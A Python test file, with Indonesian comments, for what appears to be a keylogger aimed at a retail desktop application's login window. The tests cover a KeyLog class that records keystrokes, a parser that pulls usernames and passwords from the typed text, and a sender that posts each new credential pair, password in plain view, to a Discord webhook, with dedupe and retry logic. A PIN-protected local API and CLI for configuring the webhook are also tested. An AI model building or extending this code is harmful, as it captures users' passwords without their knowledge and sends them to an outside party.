"""Webhook Discord: parse credential, embed, dedupe per username+password, API/CLI."""
import json
import os
import tempfile
import urllib.error
import urllib.request
from datetime import datetime

from src.api import reset_pin_lockout, start_bg
from src.db import (get_webhook_url, has_webhook_seen, init_db, set_webhook_url)
from src.ky import KeyLog, VK_RETURN, VK_TAB
from src.webhook import (WebhookSender, build_payload, credential_key,
                         mask_webhook_url, parse_credential, valid_webhook_url)

URL = "https://discord.com/api/webhooks/123456789/abcdefTOKEN"
LOGIN_WIN = "Ketoko.co.id Desktop, Dept : SURJO, Versi : 2.3.1.4"
LINE = "TOKOLAY\tDANDI-SR\tDANDI\t"


def _tmp():
    return os.path.join(tempfile.mkdtemp(), "wh.db")


def _sender(posts):
    """Sender dengan post_fn palsu; posts = list status yang dikembalikan."""
    calls = []

    def post_fn(url, payload):
        calls.append((url, payload))
        return posts[min(len(calls) - 1, len(posts) - 1)] if posts else 204

    s = WebhookSender(_tmp(), post_fn=post_fn, sleep_fn=lambda _: None,
                      clock=lambda: datetime(2026, 12, 26, 13, 34, 31))
    set_webhook_url(s.db, URL)
    return s, calls


def test_parse_credential():
    assert parse_credential(LINE) == ("DANDI-SR", "DANDI")
    assert parse_credential("TOKOLAY\tDANDI-SR\tDANDI") == ("DANDI-SR", "DANDI")
    assert parse_credential("r") is None
    assert parse_credential("TOKOLAY\t\tDANDI") is None
    assert parse_credential("TOKOLAY\tDANDI-SR\t") is None
    assert parse_credential("") is None


def test_embed_fields():
    p = build_payload("DANDI-SR", "DANDI", "2026-12-26 13:34:31", LOGIN_WIN)
    emb = p["embeds"][0]
    assert emb["title"] == "Login Ketoko"
    fields = {f["name"]: f["value"] for f in emb["fields"]}
    assert fields["Timestamp"] == "2026-12-26 13:34:31"
    assert fields["Username"] == "DANDI-SR"
    assert fields["Password"] == "DANDI"
    assert fields["Window"] == LOGIN_WIN
    assert "T" in emb["timestamp"]


def test_url_validate_dan_mask():
    assert valid_webhook_url(URL)
    assert not valid_webhook_url("http://discord.com/api/webhooks/x")
    assert not valid_webhook_url("https://evil.example/webhooks/x")
    assert "TOKEN" not in mask_webhook_url(URL)
    assert mask_webhook_url(URL).endswith(URL[-4:])


def test_dedupe_sama_tidak_kirim_ulang_beda_password_kirim():
    s, calls = _sender([204])
    assert s._process(LINE, LOGIN_WIN, "2026-12-26 13:34:31") is True
    assert len(calls) == 1
    assert s._process(LINE, LOGIN_WIN, "2026-12-26 13:35:00") is False
    assert len(calls) == 1
    other = "TOKOLAY\tDANDI-SR\tRAHASIA2\t"
    assert s._process(other, LOGIN_WIN, "2026-12-26 13:36:00") is True
    assert len(calls) == 2
    assert has_webhook_seen(s.db, credential_key("DANDI-SR", "DANDI"))
    assert has_webhook_seen(s.db, credential_key("DANDI-SR", "RAHASIA2"))
    assert not has_webhook_seen(s.db, credential_key("DANDI-SR", "LAIN"))


def test_gagal_tidak_ditandai_bisa_kirim_lagi():
    s, calls = _sender([500, 204])
    assert s._process(LINE, LOGIN_WIN, "t") is False
    assert not has_webhook_seen(s.db, credential_key("DANDI-SR", "DANDI"))
    assert s._process(LINE, LOGIN_WIN, "t") is True
    assert len(calls) == 2


def test_429_retry_sekali():
    s, calls = _sender([429, 204])
    assert s._process(LINE, LOGIN_WIN, "t") is True
    assert len(calls) == 2
    s2, calls2 = _sender([429, 429])
    assert s2._process(LINE, LOGIN_WIN, "t") is False
    assert len(calls2) == 2
    assert not has_webhook_seen(s2.db, credential_key("DANDI-SR", "DANDI"))


def test_tanpa_url_tidak_kirim():
    calls = []
    s = WebhookSender(_tmp(), post_fn=lambda u, p: calls.append(u) or 204)
    assert s._process(LINE, LOGIN_WIN, "t") is False
    assert calls == []
    ok, msg = s.send_test()
    assert not ok and "belum" in msg


def test_notify_worker_dan_send_test():
    import time
    calls = []
    s = WebhookSender(_tmp(), post_fn=lambda u, p: calls.append(p) or 204)
    set_webhook_url(s.db, URL)
    s.start()
    try:
        s.notify(LINE, LOGIN_WIN)
        s.notify(LINE, LOGIN_WIN)  # duplikat -> dedupe di worker
        s.notify("r", LOGIN_WIN)   # bukan credential -> abaikan
        end = time.time() + 5
        while time.time() < end and len(calls) < 1:
            time.sleep(0.02)
        time.sleep(0.2)
        assert len(calls) == 1
        ok, msg = s.send_test()
        assert ok, msg
        assert calls[-1]["embeds"][0]["title"] == "Login Ketoko (TEST)"
    finally:
        s.stop()


def test_keylog_on_save_dipanggil_setelah_enter():
    saved = []
    kl = KeyLog(db_path=_tmp(), vk_to_char=lambda vk, s, c: chr(vk).lower(),
                on_save=lambda text, win: saved.append((text, win)))
    for vk in (0x54, 0x41, 0x42, VK_TAB, 0x58, 0x59):
        kl.feed(vk, True, True, LOGIN_WIN)
    assert kl.feed(VK_RETURN, True, True, LOGIN_WIN) == "tab\txy"
    assert saved == [("tab\txy", LOGIN_WIN)]


# ---- API + CLI ----

def _get(base, path):
    try:
        with urllib.request.urlopen(base + path) as r:
            return r.status, json.load(r)
    except urllib.error.HTTPError as e:
        return e.code, json.load(e)


def _post(base, path, obj):
    data = json.dumps(obj).encode()
    req = urllib.request.Request(base + path, data=data, method="POST",
                                 headers={"Content-Type": "application/json"})
    try:
        with urllib.request.urlopen(req) as r:
            return r.status, json.load(r)
    except urllib.error.HTTPError as e:
        return e.code, json.load(e)


def test_api_webhook_set_get_clear():
    db = init_db(_tmp())
    srv = start_bg(db, 0)
    base = f"http://127.0.0.1:{srv.server_port}"
    try:
        code, _ = _get(base, "/api/webhook")
        assert code == 403
        code, _ = _post(base, "/api/webhook", {"pin": "363636", "url": "https://evil.example/x"})
        assert code == 400
        code, body = _post(base, "/api/webhook", {"pin": "363636", "url": URL})
        assert code == 200 and body == {"ok": True, "enabled": True}
        code, body = _get(base, "/api/webhook?pin=363636")
        assert code == 200 and body["enabled"] is True
        assert URL not in json.dumps(body)
        assert get_webhook_url(db) == URL
        code, body = _post(base, "/api/webhook", {"pin": "363636", "url": ""})
        assert code == 200 and body["enabled"] is False
        assert get_webhook_url(db) == ""
    finally:
        srv.shutdown()
        reset_pin_lockout()


def test_api_webhook_test_kirim(monkeypatch):
    import src.webhook as wh
    calls = []
    monkeypatch.setattr(wh, "_http_post",
                        lambda url, payload: calls.append(payload) or 204)
    db = init_db(_tmp())
    set_webhook_url(db, URL)
    srv = start_bg(db, 0)
    base = f"http://127.0.0.1:{srv.server_port}"
    try:
        code, _ = _post(base, "/api/webhook/test", {"pin": "000000"})
        assert code == 403
        reset_pin_lockout()
        code, body = _post(base, "/api/webhook/test", {"pin": "363636"})
        assert code == 200 and body == {"ok": True}
        assert calls and calls[0]["embeds"][0]["title"] == "Login Ketoko (TEST)"
    finally:
        srv.shutdown()
        reset_pin_lockout()


def test_cli_webhook_set_get_test(capsys, monkeypatch):
    import src.webhook as wh
    from src.cli import main
    monkeypatch.setattr(wh, "_http_post", lambda url, payload: 204)
    db = init_db(_tmp())
    srv = start_bg(db, 0)
    port = str(srv.server_port)
    try:
        assert main(["--port", port, "webhook", "--pin", "363636"]) == 0
        assert "nonaktif" in capsys.readouterr().out
        assert main(["--port", port, "webhook", URL, "--pin", "363636"]) == 0
        assert "disimpan" in capsys.readouterr().out
        assert main(["--port", port, "webhook", "--pin", "363636"]) == 0
        assert "aktif" in capsys.readouterr().out
        assert main(["--port", port, "webhook", "--test", "--pin", "363636"]) == 0
        assert "terkirim" in capsys.readouterr().out
        assert main(["--port", port, "webhook", "--clear", "--pin", "363636"]) == 0
        assert "nonaktif" in capsys.readouterr().out
        assert main(["--port", port, "webhook", "--pin", ""]) == 2
    finally:
        srv.shutdown()
        reset_pin_lockout()
